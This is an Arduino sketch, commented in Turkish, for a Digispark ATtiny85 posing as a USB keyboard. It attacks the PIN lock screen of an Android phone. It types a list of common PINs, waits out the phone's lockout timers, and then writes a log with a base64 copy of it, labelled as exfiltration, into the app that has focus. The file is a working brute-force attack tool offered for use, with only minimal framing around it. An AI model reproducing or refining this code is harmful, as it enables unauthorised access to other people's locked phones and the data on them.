/*
 * ============================================================
 *  android_pin_tester.ino
 *  Kart : Digispark ATtiny85 (16.5 MHz) / Micronucleus
 *  Hedef: Android kilit ekranı (PIN tuş takımı)
 *
 *  Akış:
 *    1) PIN listesini sırayla yazar
 *    2) Android'in bekleme süreleri kadar bekler
 *    3) Log + URL-safe base64 paketini ODAKLI uygulamaya yazar
 *       (exfil: açılıştan önce bir not uygulamasında imleç bırakın;
 *        kilit açılınca log doğrudan o uygulamaya düşer)
 *
 *  NOT: Android'de klavye ile tarayıcı açıp otomatik HTTP beacon
 *       atmak güvenilir değildir; bu yüzden log + hazır base64
 *       paketi ekrana yazılır (kopyala/gönder ya da ekran görüntüsü).
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1:8080"   /* issuer IP:port (log/b64 içinde geçer) */
#define ID   "and01"

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL
#define KEY_DELAY_MS    120UL
#define SUBMIT_DELAY_MS 600UL
#define LOG_TO_APP      1      /* 1 = bitince log + d=<b64> yaz */
#define PRESS_ENTER     0

/* ---------------- DENENECEK PIN'LER ----------------
   Hepsi cihazın PIN uzunluğunda olmalı (genelde 4 veya 6). */
const char* pins[] = {
  "0000",
  "1111",
  "1234",
  "4321",
  "2580",
  "0852",
  "1990",
  "0007"
};

/* Android: 5 hatalı denemeden sonra ~30 sn, sonra artarak.
   Sürüm/üreticiye göre değişir; kendi cihazında ölç ve güncelle. */
const uint32_t waitAfterAttempt[] = {
  1500UL, 1500UL, 1500UL, 1500UL, 32000UL, 32000UL, 32000UL
};

const uint8_t PIN_COUNT  = sizeof(pins) / sizeof(pins[0]);
const uint8_t WAIT_COUNT = sizeof(waitAfterAttempt) / sizeof(waitAfterAttempt[0]);

static const char B64[] PROGMEM =
  "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

/* ---------------- YARDIMCILAR ---------------- */
static void typeStr(const char *s) {
  while (*s) {
    DigiKeyboard.print(*s++);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

static void b64enc(char *out, const char *in, uint8_t n) {
  uint8_t i = 0, o = 0, rem;
  while (i + 3 <= n) {
    uint32_t v = ((uint32_t)(uint8_t)in[i] << 16) |
                 ((uint32_t)(uint8_t)in[i + 1] << 8) |
                 (uint8_t)in[i + 2];
    out[o++] = (char)pgm_read_byte(&B64[(v >> 18) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 12) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 6) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[v & 63]);
    i += 3;
  }
  rem = n - i;
  if (rem == 1) {
    uint32_t v = (uint32_t)(uint8_t)in[i] << 16;
    out[o++] = (char)pgm_read_byte(&B64[(v >> 18) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 12) & 63]);
  } else if (rem == 2) {
    uint32_t v = ((uint32_t)(uint8_t)in[i] << 16) |
                 ((uint32_t)(uint8_t)in[i + 1] << 8);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 18) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 12) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 6) & 63]);
  }
  out[o] = 0;
}

/* ---------------- EXFIL ---------------- */
static void exfil(void) {
  char log[16];
  char b64[28];
  uint8_t n = 0;
  const char *last = pins[PIN_COUNT - 1];

  log[n++] = 'a';
  log[n++] = '=';
  log[n++] = (char)('0' + (PIN_COUNT / 10) % 10);
  log[n++] = (char)('0' + PIN_COUNT % 10);
  log[n++] = ';';
  log[n++] = 'l';
  log[n++] = '=';
  while (*last && n < 14) {
    log[n++] = *last++;
  }

  b64enc(b64, log, n);

  typeStr(log);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(400);
  typeStr("d=");
  typeStr(b64);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

/* ---------------- ANA AKIŞ ---------------- */
void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);
}

void loop() {
  static uint8_t i = 0;
  static uint8_t state = 0;

  if (state == 2) {
    DigiKeyboard.delay(1000);
    return;
  }

  if (state == 0) {
    typeStr(pins[i]);
    DigiKeyboard.delay(SUBMIT_DELAY_MS);

#if PRESS_ENTER
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(300);
#endif

    DigiKeyboard.delay(waitAfterAttempt[i < WAIT_COUNT ? i : WAIT_COUNT - 1]);

    i++;
    if (i >= PIN_COUNT) {
      state = LOG_TO_APP ? 1 : 2;
    }
    return;
  }

  exfil();
  state = 2;
}
